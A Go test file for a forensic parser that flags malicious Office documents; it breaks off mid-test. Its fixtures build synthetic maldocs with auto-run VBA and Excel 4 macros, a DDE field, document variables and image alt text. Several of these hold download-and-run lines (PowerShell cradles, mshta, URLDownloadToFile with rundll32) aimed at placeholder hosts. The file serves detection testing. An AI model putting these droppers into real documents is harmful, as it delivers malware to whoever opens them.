package officedoc

import (
	"archive/zip"
	"bytes"
	"encoding/base64"
	"encoding/binary"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"unicode/utf16"

	"tracefall/internal/model"
	"tracefall/internal/parsers"
)

func TestDetectAndConfirmContent(t *testing.T) {
	p := New()
	if p.Name() != "officedoc@1" {
		t.Fatalf("Name() = %q, want officedoc@1", p.Name())
	}
	if p.ArtifactType() != model.ArtifactOfficeDocument {
		t.Fatalf("ArtifactType() = %q, want %q", p.ArtifactType(), model.ArtifactOfficeDocument)
	}

	goodPaths := []string{
		"Users/alice/Downloads/doc1.docm",
		"Users/alice/Desktop/REPORT.XLSM",
		"deck.pptm",
		"template.dotm",
		"sheet.xltm",
		"legacy.doc",
		"budget.xls",
		"slides.ppt",
		"clean.docx",
		"data.xlsx",
		"notes.pptx",
	}
	for _, gp := range goodPaths {
		if !p.Detect(gp) {
			t.Errorf("Detect(%q) = false, want true", gp)
		}
	}

	badPaths := []string{
		"",
		"Users/alice/Downloads/",
		"Users/alice/Downloads/._doc1.docm",
		"Users/alice/Downloads/readme.txt",
		"Users/alice/Downloads/archive.zip",
		"Users/alice/Downloads/console.msc",
	}
	for _, bp := range badPaths {
		if p.Detect(bp) {
			t.Errorf("Detect(%q) = true, want false", bp)
		}
	}

	if !p.ConfirmContent([]byte{'P', 'K', 0x03, 0x04, 0x14, 0x00}) {
		t.Error("ConfirmContent(ZIP) = false, want true")
	}
	if !p.ConfirmContent([]byte{0xD0, 0xCF, 0x11, 0xE0, 0xA1, 0xB1, 0x1A, 0xE1, 0x00}) {
		t.Error("ConfirmContent(OLE2) = false, want true")
	}
	if p.ConfirmContent([]byte("plain text file")) {
		t.Error("ConfirmContent(plain text) = true, want false")
	}
	if p.ConfirmContent([]byte{'P', 'K'}) {
		t.Error("ConfirmContent(short) = true, want false")
	}
}

func TestOVBARoundTripAndEdgeCases(t *testing.T) {
	// Include repetitive substrings so the compressor emits CopyTokens and
	// verify multi-chunk (>4096 bytes) decompression.
	baseSrc := "Attribute VB_Name = \"Module1\"\r\n" +
		"Sub AutoOpen()\r\n" +
		"    Dim s As String\r\n" +
		"    s = \"AAAAAAAAAAAAAAAABBBBBBBBBBBBBBBB\"\r\n" +
		"    CreateObject(\"WScript.Shell\").Run \"cmd.exe /c echo hello\"\r\n" +
		"End Sub\r\n"
	longSrc := strings.Repeat(baseSrc, 35) // > 5000 bytes across multiple 4096-byte chunks

	compressed := compressOVBA([]byte(longSrc))
	if len(compressed) >= len(longSrc) {
		t.Fatalf("expected compressed size (%d) < raw size (%d)", len(compressed), len(longSrc))
	}

	got, err := DecompressOVBA(compressed, maxOVBAOutputBytes)
	if err != nil {
		t.Fatalf("DecompressOVBA failed: %v", err)
	}
	if string(got) != longSrc {
		t.Fatalf("round-trip mismatch: got %d bytes, want %d bytes", len(got), len(longSrc))
	}

	// Verify uncompressed raw chunk (CompressedChunkFlag = 0).
	rawPayload := []byte("Sub RawChunk()\r\nEnd Sub\r\n")
	rawContainer := []byte{0x01}
	hdr := uint16(len(rawPayload)-1) | ovbaChunkSigValue // flag bit 15 = 0
	var hb [2]byte
	binary.LittleEndian.PutUint16(hb[:], hdr)
	rawContainer = append(rawContainer, hb[:]...)
	rawContainer = append(rawContainer, rawPayload...)
	gotRaw, err := DecompressOVBA(rawContainer, maxOVBAOutputBytes)
	if err != nil {
		t.Fatalf("DecompressOVBA(raw chunk) failed: %v", err)
	}
	if string(gotRaw) != string(rawPayload) {
		t.Fatalf("raw chunk mismatch: got %q, want %q", string(gotRaw), string(rawPayload))
	}

	// Verify PerformanceCache prefix + VBA/dir TextOffset parsing + scan fallback.
	perfCache := bytes.Repeat([]byte{0xCC, 0x00, 0x55, 0x10}, 16) // 64 bytes of p-code prefix
	moduleStream := append(append([]byte(nil), perfCache...), compressOVBA([]byte(baseSrc))...)
	dirStream := buildSyntheticDirStream("Module1", uint32(len(perfCache)))

	offsets := ParseDirModuleOffsets(dirStream, maxOVBAOutputBytes)
	off, ok := offsets["module1"]
	if !ok || off != uint32(len(perfCache)) {
		t.Fatalf("ParseDirModuleOffsets got (%d, %v), want (%d, true)", off, ok, len(perfCache))
	}

	decWithOff, ok := ExtractVBASource(moduleStream, off, true, maxOVBAOutputBytes)
	if !ok || !strings.Contains(decWithOff, "CreateObject(\"WScript.Shell\")") {
		t.Fatalf("ExtractVBASource(with offset) failed: ok=%v src=%q", ok, decWithOff)
	}

	decFallback, ok := ExtractVBASource(moduleStream, 0, false, maxOVBAOutputBytes)
	if !ok || !strings.Contains(decFallback, "CreateObject(\"WScript.Shell\")") {
		t.Fatalf("ExtractVBASource(fallback scan) failed: ok=%v src=%q", ok, decFallback)
	}

	// Malformed inputs must fail cleanly.
	if _, err := DecompressOVBA([]byte{0x00, 0x01, 0x02}, 1024); err == nil {
		t.Error("expected error for wrong signature byte")
	}
	if _, err := DecompressOVBA([]byte{0x01, 0x10, 0xB0}, 1024); err == nil {
		t.Error("expected error for truncated chunk")
	}
}

func TestOOXMLDocmWithCompressedVBAAndPowerShell(t *testing.T) {
	psPlain := `IWR -Uri https://cdn.example.test/stage.ps1 -OutFile $env:TEMP\a.ps1`
	psEnc := encodeUTF16LEBase64(psPlain)

	vbaModule1 := "Attribute VB_Name = \"Module1\"\r\n" +
		"Sub AutoOpen()\r\n" +
		"    Dim k As Integer\r\n" +
		"    k = 65 Xor 12\r\n" +
		"    Dim p As String\r\n" +
		"    p = Chr(112) & Chr(111) & Chr(119) & Chr(101)\r\n" +
		"    CreateObject(\"WScript.Shell\").Run \"powershell.exe -enc " + psEnc + "\", 0\r\n" +
		"End Sub\r\n"

	vbaThisDoc := "Attribute VB_Name = \"ThisDocument\"\r\n" +
		"Private Sub Document_Open()\r\n" +
		"    AutoOpen\r\n" +
		"End Sub\r\n"

	perfPrefix := make([]byte, 32)
	mod1Stream := append(append([]byte(nil), perfPrefix...), compressOVBA([]byte(vbaModule1))...)
	thisDocStream := compressOVBA([]byte(vbaThisDoc))
	dirStream := buildSyntheticDirStream("Module1", uint32(len(perfPrefix)))

	vbaProjBin := buildNestedOLE2([]oleNode{
		{
			name: "VBA",
			children: []oleNode{
				{name: "dir", data: dirStream},
				{name: "Module1", data: mod1Stream},
				{name: "ThisDocument", data: thisDocStream},
			},
		},
	})

	coreXML := `<?xml version="1.0" encoding="UTF-8"?>
<cp:coreProperties xmlns:cp="http://schemas.openxmlformats.org/package/2006/metadata/core-properties" xmlns:dcterms="http://purl.org/dc/terms/">
  <dcterms:modified>2025-02-10T09:30:00Z</dcterms:modified>
</cp:coreProperties>`

	docmBytes := buildZip(t, map[string][]byte{
		"[Content_Types].xml": []byte(`<Types/>`),
		"word/document.xml":   []byte(`<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body><w:p><w:r><w:t>Invoice</w:t></w:r></w:p></w:body></w:document>`),
		"word/vbaProject.bin": vbaProjBin,
		"docProps/core.xml":   []byte(coreXML),
	})

	docPath := writeTempFile(t, "doc1.docm", docmBytes)
	res, err := New().ParseWithContext(docPath, parsers.ParseContext{
		EvidencePath: "Users/alice/Downloads/doc1.docm",
	})
	if err != nil {
		t.Fatalf("ParseWithContext failed: %v", err)
	}
	if len(res.Events) != 1 {
		t.Fatalf("got %d events, want 1", len(res.Events))
	}

	ev := res.Events[0]
	if ev.EventType != model.EventOfficeMacro {
		t.Errorf("EventType = %q, want %q", ev.EventType, model.EventOfficeMacro)
	}
	if ev.ArtifactType != model.ArtifactOfficeDocument {
		t.Errorf("ArtifactType = %q, want %q", ev.ArtifactType, model.ArtifactOfficeDocument)
	}
	if ev.User != "alice" {
		t.Errorf("User = %q, want alice", ev.User)
	}
	if ev.Timestamp.IsZero() {
		t.Error("expected non-zero Timestamp from core.xml")
	}

	assertExtraEq(t, ev.Extra, "doc_format", "ooxml")
	assertExtraEq(t, ev.Extra, "macro_type", "vba")
	assertExtraEq(t, ev.Extra, "has_auto_exec", "true")
	assertExtraEq(t, ev.Extra, "has_execution_sink", "true")
	assertExtraContains(t, ev.Extra, "macro_modules", "Module1")
	assertExtraContains(t, ev.Extra, "macro_modules", "ThisDocument")
	assertExtraContains(t, ev.Extra, "auto_exec_hooks", "AutoOpen")
	assertExtraContains(t, ev.Extra, "auto_exec_hooks", "Document_Open")
	assertExtraContains(t, ev.Extra, "execution_sinks", "WScript.Shell")
	assertExtraContains(t, ev.Extra, "execution_sinks", "CreateObject")
	assertExtraContains(t, ev.Extra, "execution_sinks", "powershell")
	assertExtraContains(t, ev.Extra, "obfuscation_indicators", "powershell_encoded")
	assertExtraContains(t, ev.Extra, "obfuscation_indicators", "base64")
	assertExtraContains(t, ev.Extra, "obfuscation_indicators", "chr_concat")
	assertExtraContains(t, ev.Extra, "obfuscation_indicators", "xor")
	assertExtraContains(t, ev.Extra, "urls", "https://cdn.example.test/stage.ps1")
	assertExtraContains(t, ev.Extra, "decoded_preview", "https://cdn.example.test/stage.ps1")
}

func TestOOXMLExcel4XLM(t *testing.T) {
	xlmSheet := `<?xml version="1.0" encoding="UTF-8"?>
<xm:macrosheet xmlns:xm="http://schemas.microsoft.com/office/excel/2006/main">
  <sheetData>
    <row r="1"><c r="A1"><f>AUTO_OPEN()</f></c></row>
    <row r="2"><c r="A2"><f>REGISTER("Kernel32","VirtualAlloc","JJJJJ","AllocMem")</f></c></row>
    <row r="3"><c r="A3"><f>CALL("Kernel32","WriteProcessMemory","JJJJJ",0,0)</f></c></row>
    <row r="4"><c r="A4"><f>CALL("Kernel32","CreateThread","JJJJJJJ",0)</f></c></row>
    <row r="5"><c r="A5"><f>CALL("urlmon","URLDownloadToFileA","JJCCJJ",0,"https://updates.example.test/payload.bin","C:\temp\p.dll",0,0)</f></c></row>
    <row r="6"><c r="A6"><f>FORMULA(CHAR(65)&amp;CHAR(66)&amp;CHAR(67)&amp;BITXOR(12,34))</f></c></row>
    <row r="7"><c r="A7"><f>EXEC("rundll32.exe C:\temp\p.dll,Entry")</f></c></row>
  </sheetData>
</xm:macrosheet>`

	xlsmBytes := buildZip(t, map[string][]byte{
		"[Content_Types].xml":      []byte(`<Types/>`),
		"xl/workbook.xml":          []byte(`<workbook><definedNames><definedName name="_xlnm.Auto_Open">Sheet1!$A$1</definedName></definedNames></workbook>`),
		"xl/macrosheets/sheet1.xml": []byte(xlmSheet),
	})

	p := writeTempFile(t, "sheet1.xlsm", xlsmBytes)
	res, err := New().Parse(p)
	if err != nil {
		t.Fatalf("Parse failed: %v", err)
	}
	if len(res.Events) != 1 {
		t.Fatalf("got %d events, want 1", len(res.Events))
	}

	ev := res.Events[0]
	assertExtraEq(t, ev.Extra, "doc_format", "ooxml")
	assertExtraEq(t, ev.Extra, "macro_type", "xlm4")
	assertExtraEq(t, ev.Extra, "has_auto_exec", "true")
	assertExtraEq(t, ev.Extra, "has_execution_sink", "true")
	assertExtraContains(t, ev.Extra, "macro_modules", "xl/macrosheets/sheet1.xml")
	assertExtraContains(t, ev.Extra, "auto_exec_hooks", "Auto_Open")
	assertExtraContains(t, ev.Extra, "execution_sinks", "VirtualAlloc")
	assertExtraContains(t, ev.Extra, "execution_sinks", "WriteProcessMemory")
	assertExtraContains(t, ev.Extra, "execution_sinks", "CreateThread")
	assertExtraContains(t, ev.Extra, "execution_sinks", "URLDownloadToFile")
	assertExtraContains(t, ev.Extra, "execution_sinks", "EXEC")
	assertExtraContains(t, ev.Extra, "execution_sinks", "REGISTER")
	assertExtraContains(t, ev.Extra, "obfuscation_indicators", "chr_concat")
	assertExtraContains(t, ev.Extra, "obfuscation_indicators", "xor")
	assertExtraContains(t, ev.Extra, "urls", "https://updates.example.test/payload.bin")
}

func TestOOXMLExternalTemplate(t *testing.T) {
	rels := `<?xml version="1.0" encoding="UTF-8"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="https://templates.example.test/remote.dotm" TargetMode="External"/>
</Relationships>`

	docxBytes := buildZip(t, map[string][]byte{
		"word/document.xml":            []byte(`<w:document/>`),
		"word/_rels/settings.xml.rels": []byte(rels),
	})

	p := writeTempFile(t, "remote_tpl.docx", docxBytes)
	res, err := New().Parse(p)
	if err != nil {
		t.Fatalf("Parse failed: %v", err)
	}
	if len(res.Events) != 1 {
		t.Fatalf("got %d events, want 1", len(res.Events))
	}
	ev := res.Events[0]
	assertExtraEq(t, ev.Extra, "macro_type", "external_template")
	assertExtraContains(t, ev.Extra, "urls", "https://templates.example.test/remote.dotm")
	assertExtraContains(t, ev.Extra, "external_targets", "https://templates.example.test/remote.dotm")
}

func TestOOXMLDDEAutoSplitRuns(t *testing.T) {
	docXML := `<?xml version="1.0" encoding="UTF-8"?>
<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">
  <w:body>
    <w:p>
      <w:r><w:fldChar w:fldCharType="begin"/></w:r>
      <w:r><w:instrText>DDE</w:instrText></w:r>
      <w:r><w:instrText>AUTO c:\windows\system32\cmd.exe "/k powershell.exe -c iwr http://198.51.100.10/a.ps1"</w:instrText></w:r>
      <w:r><w:fldChar w:fldCharType="end"/></w:r>
    </w:p>
  </w:body>
</w:document>`

	docxBytes := buildZip(t, map[string][]byte{
		"word/document.xml": []byte(docXML),
	})

	p := writeTempFile(t, "dde.docx", docxBytes)
	res, err := New().Parse(p)
	if err != nil {
		t.Fatalf("Parse failed: %v", err)
	}
	if len(res.Events) != 1 {
		t.Fatalf("got %d events, want 1", len(res.Events))
	}
	ev := res.Events[0]
	assertExtraEq(t, ev.Extra, "macro_type", "dde")
	assertExtraEq(t, ev.Extra, "has_execution_sink", "true")
	assertExtraContains(t, ev.Extra, "execution_sinks", "cmd.exe")
	assertExtraContains(t, ev.Extra, "execution_sinks", "powershell")
	assertExtraContains(t, ev.Extra, "urls", "http://198.51.100.10/a.ps1")
}

func TestOOXMLDocVarsAndAlternativeText(t *testing.T) {
	settingsXML := `<?xml version="1.0" encoding="UTF-8"?>
<w:settings xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">
  <w:docVars>
    <w:docVar w:name="stage1" w:val="mshta.exe https://cdn.example.test/drop.hta"/>
  </w:docVars>
</w:settings>`

	docXML := `<?xml version="1.0" encoding="UTF-8"?>
<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main" xmlns:wp="http://schemas.openxmlformats.org/drawingml/2006/wordprocessingDrawing">
  <w:body>
    <w:p>
      <wp:docPr id="1" name="Picture 1" descr="powershell.exe -nop -w hidden -c Invoke-Expression (New-Object Net.WebClient).DownloadString('http://198.51.100.22/s.ps1')"/>
    </w:p>
  </w:body>
</w:document>`

	docxBytes := buildZip(t, map[string][]byte{
		"word/settings.xml": []byte(settingsXML),
		"word/document.xml": []byte(docXML),
	})

	p := writeTempFile(t, "staged.docx", docxBytes)
	res, err := New().Parse(p)
	if err != nil {
		t.Fatalf("Parse failed: %v", err)
	}
	if len(res.Events) != 1 {
		t.Fatalf("got %d events, want 1", len(res.Events))
	}
	ev := res.Events[0]
	assertExtraEq(t, ev.Extra, "macro_type", "docvars")
	assertExtraContains(t, ev.Extra, "obfuscation_indicators", "docvars")
	assertExtraContains(t, ev.Extra, "obfuscation_indicators", "alt_text_staging")
	assertExtraContains(t, ev.Extra, "docvar_names", "stage1")
	assertExtraContains(t, ev.Extra, "execution_sinks", "mshta")
	assertExtraContains(t, ev.Extra, "execution_sinks", "powershell")
	assertExtraContains(t, ev.Extra, "urls", "https://cdn.example.test/drop.hta")
	assertExtraContains(t, ev.Extra, "urls", "http://198.51.100.22/s.ps1")
}

func TestLegacyOLE2DocWithMacros(t *testing.T) {
	vbaCode := "Attribute VB_Name = \"Loader\"\r\n" +
		"Sub Document_Open()\r\n" +
		"    Shell \"wscript.exe //nologo C:\\temp\\run.vbs\", vbHide\r\n" +
		"End Sub\r\n"

	oleBytes := buildNestedOLE2([]oleNode{
		{name: "WordDocument", data: []byte("Normal body text http://198.51.100.40/stage.vbs end")},
		{
			name: "Macros",
			children: []oleNode{
				{
					name: "VBA",
					children: []oleNode{
						{name: "Loader", data: compressOVBA([]byte(vbaCode))},
					},
				},
			},
		},
	})

	p := writeTempFile(t, "legacy.doc", oleBytes)
	res, err := New().Parse(p)
	if err != nil {
		t.Fatalf("Parse failed: %v", err)
	}
	if len(res.Events) != 1 {
		t.Fatalf("got %d events, want 1", len(res.Events))
	}
	ev := res.Events[0]
	assertExtraEq(t, ev.Extra, "doc_format", "ole2")
	assertExtraEq(t, ev.Extra, "macro_type", "vba")
	assertExtraEq(t, ev.Extra, "has_auto_exec", "true")
	assertExtraEq(t, ev.Extra, "has_execution_sink", "true")
	assertExtraContains(t, ev.Extra, "macro_modules", "Loader")
	assertExtraContains(t, ev.Extra, "auto_exec_hooks", "Document_Open")
	assertExtraContains(t, ev.Extra, "execution_sinks", "Shell")
	assertExtraContains(t, ev.Extra, "execution_sinks", "wscript")
	assertExtraContains(t, ev.Extra, "urls", "http://198.51.100.40/stage.vbs")
}

func TestCleanBenignDocumentsEmitZeroEvents(t *testing.T) {
	benignDocx := buildZip(t, map[string][]byte{
		"[Content_Types].xml": []byte(`<Types/>`),
		"word/document.xml": []byte(`<?xml version="1.0" encoding="UTF-8"?>
<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main" xmlns:wp="http://schemas.openxmlformats.org/drawingml/2006/wordprocessingDrawing">
  <w:body>
    <w:p><w:r><w:t>Quarterly status summary for team review.</w:t></w:r></w:p>
    <w:p><wp:docPr id="1" name="Logo" descr="Company Logo"/></w:p>
  </w:body>
</w:document>`),
		"word/settings.xml": []byte(`<?xml version="1.0" encoding="UTF-8"?>
<w:settings xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">
  <w:docVars><w:docVar w:name="DocVersion" w:val="1.0"/></w:docVars>
</w:settings>`),
		"word/_rels/document.xml.rels": []byte(`<?xml version="1.0" encoding="UTF-8"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" Target="https://www.example.test/docs" TargetMode="External"/>
</Relationships>`),
	})

	p1 := writeTempFile(t, "clean.docx", benignDocx)
	res1, err := New().Parse(p1)
	if err != nil {
		t.Fatalf("Parse(clean.docx) error: %v", err)
	}
	if len(res1.Events) != 0 {
		t.Fatalf("clean.docx emitted %d events, want 0: %+v", len(res1.Events), res1.Events)
	}

	benignXlsx := buildZip(t, map[string][]byte{
		"xl/workbook.xml":           []byte(`<workbook/>`),
		"xl/worksheets/sheet1.xml": []byte(`<worksheet><sheetData><row r="1"><c r="A1"><v>42</v></c></row></sheetData></worksheet>`),
	})
	p2 := writeTempFile(t, "clean.xlsx", benignXlsx)
	res2, err := New().Parse(p2)
	if err != nil {
		t.Fatalf("Parse(clean.xlsx) error: %v", err)
	}
	if len(res2.Events) != 0 {
		t.Fatalf("clean.xlsx emitted %d events, want 0", len(res2.Events))
	}

	benignOLE := buildNestedOLE2([]oleNode{
		{name: "WordDocument", data: []byte("Meeting notes for Q1 planning.")},
	})
	p3 := writeTempFile(t, "clean.doc", benignOLE)
	res3, err := New().Parse(p3)
	if err != nil {
		t.Fatalf("Parse(clean.doc) error: %v", err)
	}
	if len(res3.Events) != 0 {
		t.Fatalf("clean.doc emitted %d events, want 0", len(res3.Events))
	}
}

func TestInvalidUTF8Base64RejectedAndNoSpuriousIndicator(t *testing.T) {
	// Raw binary bytes that are invalid UTF-8: in Go, unicode.IsPrint(utf8.RuneError)
	// returns true, so isMostlyPrintable must explicitly reject invalid UTF-8 / RuneError.
	badBytes := []byte{
		0xFF, 0xFE, 0x80, 0x81, 0x82, 0x83, 0xC0, 0xAF,
		0xE0, 0x80, 0x80, 0xF5, 0x90, 0xA0, 0xB0, 0xC1,
		0xFE, 0xFF, 0xD8, 0x00, 0xDC, 0x00, 0x9F, 0x8E,
		0x8D, 0x8C, 0x8B, 0x8A, 0x89, 0x88, 0x87, 0x86,
		0xE1, 0x20, 0xF0, 0x28, 0x8C, 0xBC, 0xED, 0xA0,
	}
	if isMostlyPrintable(string(badBytes)) {
		t.Fatal("isMostlyPrintable accepted invalid UTF-8 byte sequence")
	}
	if isMostlyPrintable("valid prefix \uFFFD suffix") {
		t.Fatal("isMostlyPrintable accepted explicit utf8.RuneError")
	}

	b64Binary := base64.StdEncoding.EncodeToString(badBytes)
	if _, ok := decodeBase64Readable(b64Binary); ok {
		t.Fatalf("decodeBase64Readable unexpectedly accepted invalid UTF-8 base64 blob %q", b64Binary)
	}

	// Embed a 48+ char Base64-like token decoding to invalid UTF-8 inside a VBA macro
	// with no real Base64 payload or Base64 API calls.
	vbaCode := "Attribute VB_Name = \"Module1\"\r\n" +
		"Sub AutoOpen()\r\n" +
		"    Dim token As String\r\n" +
		"    token = \"" + b64Binary + "\"\r\n" +
		"    Shell \"cmd.exe /c whoami\", vbHide\r\n" +
		"End Sub\r\n"

	vbaProjBin := buildNestedOLE2([]oleNode{
		{
			name: "VBA",
			children: []oleNode{
				{name: "Module1", data: compressOVBA([]byte(vbaCode))},
			},
		},
	})

	docmBytes := buildZip(t, map[string][]byte{
		"[Content_Types].xml": []byte(`<Types/>`),
		"word/document.xml":   []byte(`<w:document/>`),
		"word/vbaProject.bin": vbaProjBin,
	})

	p := writeTempFile(t, "binary_token.docm", docmBytes)
	res, err := New().Parse(p)
	if err != nil {
		t.Fatalf("Parse failed: %v", err)
	}
	if len(res.Events) != 1 {
		t.Fatalf("got %d events, want 1", len(res.Events))
	}

	ev := res.Events[0]
	if strings.Contains(ev.Extra["obfuscation_indicators"], "base64") {
		t.Errorf("spurious base64 indicator emitted for binary-decoding token: %q", ev.Extra["obfuscation_indicators"])
	}
	if strings.ContainsRune(ev.Extra["decoded_preview"], '\uFFFD') {
		t.Errorf("decoded_preview corrupted with RuneError: %q", ev.Extra["decoded_preview"])
	}
	assertExtraContains(t, ev.Extra, "decoded_preview", "AutoOpen")
}

func TestOOXMLCorePropsAuthorAndLastModifiedBy(t *testing.T) {
	vbaCode := "Attribute VB_Name = \"Module1\"\r\n" +
		"Sub AutoOpen()\r\n" +
		"    Shell \"cmd.exe /c hostname\"\r\n" +
		"End Sub\r\n"

	vbaProjBin := buildNestedOLE2([]oleNode{
		{
			name: "VBA",
			children: []oleNode{
				{name: "Module1", data: compressOVBA([]byte(vbaCode))},
			},
		},
	})

	coreXML := `<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<cp:coreProperties xmlns:cp="http://schemas.openxmlformats.org/package/2006/metadata/core-properties"
                   xmlns:dc="http://purl.org/dc/elements/1.1/"
                   xmlns:dcterms="http://purl.org/dc/terms/">
  <dc:creator>Jane Analyst</dc:creator>
  <cp:lastModifiedBy>John Reviewer</cp:lastModifiedBy>
  <dcterms:created>2025-01-15T08:00:00Z</dcterms:created>
  <dcterms:modified>2025-02-20T14:45:00Z</dcterms:modified>
</cp:coreProperties>`

	docmBytes := buildZip(t, map[string][]byte{
		"[Content_Types].xml": []byte(`<Types/>`),
		"word/document.xml":   []byte(`<w:document/>`),
		"word/vbaProject.bin": vbaProjBin,
		"docProps/core.xml":   []byte(coreXML),
	})

	p := writeTempFile(t, "authored.docm", docmBytes)
	res, err := New().Parse(p)
	if err != nil {
		t.Fatalf("Parse failed: %v", err)
	}
	if len(res.Events) != 1 {
		t.Fatalf("got %d events, want 1", len(res.Events))
	}
	ev := res.Events[0]
	assertExtraEq(t, ev.Extra, "doc_author", "Jane Analyst")
	assertExtraEq(t, ev.Extra, "doc_last_modified_by", "John Reviewer")
	if ev.Timestamp.IsZero() {
		t.Error("expected non-zero Timestamp from core.xml")
	}

	// Clean benign document with core.xml author metadata must still emit 0 events.
	benignBytes := buildZip(t, map[string][]byte{
		"[Content_Types].xml": []byte(`<Types/>`),
		"word/document.xml":   []byte(`<w:document><w:body><w:p><w:r><w:t>Hello</w:t></w:r></w:p></w:body></w:document>`),
		"docProps/core.xml":   []byte(coreXML),
	})
	pBenign := writeTempFile(t, "benign_authored.docx", benignBytes)
	resBenign, err := New().Parse(pBenign)
	if err != nil {
		t.Fatalf("Parse(benign) failed: %v", err)
	}
	if len(resBenign.Events) != 0 {
		t.Fatalf("benign authored document emitted %d events, want 0", len(resBenign.Events))
	}
}

func TestOOXMLJPEGTrailingOverlayDetection(t *testing.T) {
	// Build a structurally valid JPEG with APP1 containing an EXIF thumbnail (with its own EOI),
	// followed by SOS scan data, final EOI (0xFF 0xD9), and a 2048-byte appended overlay payload
	// (including a decoy 0xFF 0xD9 inside the payload to verify structural EOI detection).
	var jpegBase bytes.Buffer
	jpegBase.Write([]byte{0xFF, 0xD8}) // SOI
	// APP1 segment with embedded thumbnail EOI (0xFF 0xD9).
	app1Body := []byte("Exif\x00\x00\xFF\xD8\x01\x02\xFF\xD9")
	jpegBase.Write([]byte{0xFF, 0xE1})
	var lenBuf [2]byte
	binary.BigEndian.PutUint16(lenBuf[:], uint16(len(app1Body)+2))
	jpegBase.Write(lenBuf[:])
	jpegBase.Write(app1Body)
	// SOS segment + entropy-coded scan data (with stuffed 0xFF 0x00 and restart marker 0xFF 0xD0).
	sosHeader := []byte{0x01, 0x01, 0x00, 0x00, 0x3F, 0x00}
	jpegBase.Write([]byte{0xFF, 0xDA})
	binary.BigEndian.PutUint16(lenBuf[:], uint16(len(sosHeader)+2))
	jpegBase.Write(lenBuf[:])
	jpegBase.Write(sosHeader)
	jpegBase.Write([]byte{0x12, 0x34, 0xFF, 0x00, 0x56, 0xFF, 0xD0, 0x78, 0x9A})
	jpegBase.Write([]byte{0xFF, 0xD9}) // Main image EOI

	// 1. Positive: 2048-byte trailing overlay appended after main EOI.
	overlay := bytes.Repeat([]byte("A"), 2048)
	overlay[1900] = 0xFF
	overlay[1901] = 0xD9
	stegoJPEG := append(append([]byte(nil), jpegBase.Bytes()...), overlay...)

	docxStego := buildZip(t, map[string][]byte{
		"[Content_Types].xml":  []byte(`<Types/>`),
		"word/document.xml":    []byte(`<w:document/>`),
		"word/media/image1.jpg": stegoJPEG,
	})
	pStego := writeTempFile(t, "stego_media.docx", docxStego)
	res, err := New().Parse(pStego)
	if err != nil {
		t.Fatalf("Parse(stego_media.docx) failed: %v", err)
	}
	if len(res.Events) != 1 {
		t.Fatalf("got %d events, want 1", len(res.Events))
	}
	ev := res.Events[0]
	assertExtraEq(t, ev.Extra, "jpeg_trailing_overlay", "word/media/image1.jpg:2048B")
	assertExtraContains(t, ev.Extra, "obfuscation_indicators", "media_trailing_overlay")

	// 2. Positive (minimal non-standard JPEG fallback path) with .jpeg extension.
	minimalJPEG := append([]byte{0xFF, 0xD8, 0x11, 0x22, 0x33, 0xFF, 0xD9}, bytes.Repeat([]byte("B"), 1500)...)
	docxMin := buildZip(t, map[string][]byte{
		"[Content_Types].xml":    []byte(`<Types/>`),
		"word/document.xml":      []byte(`<w:document/>`),
		"word/media/photo2.jpeg": minimalJPEG,
	})
	pMin := writeTempFile(t, "minimal_media.docx", docxMin)
	resMin, err := New().Parse(pMin)
	if err != nil {
		t.Fatalf("Parse(minimal_media.docx) failed: %v", err)
	}
	if len(resMin.Events) != 1 {
		t.Fatalf("got %d events, want 1", len(resMin.Events))
	}
	assertExtraEq(t, resMin.Events[0].Extra, "jpeg_trailing_overlay", "word/media/photo2.jpeg:1500B")
	assertExtraContains(t, resMin.Events[0].Extra, "obfuscation_indicators", "media_trailing_overlay")

	// 3. Negative: clean JPEG (0 trailing bytes) and small padding (512 bytes <= 1024) emit 0 events.
	paddedSmall := append(append([]byte(nil), jpegBase.Bytes()...), make([]byte, 512)...)
	docxClean := buildZip(t, map[string][]byte{
		"[Content_Types].xml":  []byte(`<Types/>`),
		"word/document.xml":    []byte(`<w:document/>`),
		"word/media/clean1.jpg": jpegBase.Bytes(),
		"word/media/clean2.jpg": paddedSmall,
	})
	pClean := writeTempFile(t, "clean_media.docx", docxClean)
	resClean, err := New().Parse(pClean)
	if err != nil {
		t.Fatalf("Parse(clean_media.docx) failed: %v", err)
	}
	if len(resClean.Events) != 0 {
		t.Fatalf("clean media document emitted %d events, want 0: %+v", len(resClean.Events), resClean.Events)
	}
}

func TestOLE2BIFF8XLMMacroVeryHiddenAutoOpen(t *testing.T) {
	var wb bytes.Buffer
	writeBIFFRecord(&wb, biffRecBOF, buildBIFF8BOF(biffVersionBIFF8, 0x0005))
	writeBIFFRecord(&wb, biffRecBOUNDSHEET, buildBIFF8BoundSheet(0x00000100, biffVisVisible, biffSheetTypeWorksheet, "Sheet1", false))
	writeBIFFRecord(&wb, biffRecBOUNDSHEET, buildBIFF8BoundSheet(0x00000200, biffVisVeryHidden, biffSheetTypeXLMMacro, "Macro1", false))
	writeBIFFRecord(&wb, biffRecNAME, buildBIFF8BuiltinName(0x01, false))
	writeBIFFRecord(&wb, biffRecSTRING, buildBIFF8XLUnicodeString(`=CALL("urlmon","URLDownloadToFileA","JJCCJJ",0,"https://example.invalid/stage.dll","C:\Users\Public\s.dll",0,0)`, false))
	writeBIFFRecord(&wb, biffRecEOF, nil)

	xlsBytes := buildNestedOLE2([]oleNode{
		{name: "Workbook", data: wb.Bytes()},
	})

	p := writeTempFile(t, "invoice_xlm.xls", xlsBytes)
	res, err := New().ParseWithContext(p, parsers.ParseContext{
		EvidencePath: "Users/alice/Downloads/invoice_xlm.xls",
	})
	if err != nil {
		t.Fatalf("ParseWithContext failed: %v", err)
	}
	if len(res.Events) != 1 {
		t.Fatalf("got %d events, want 1", len(res.Events))
	}

	ev := res.Events[0]
	if ev.EventType != model.EventOfficeMacro {
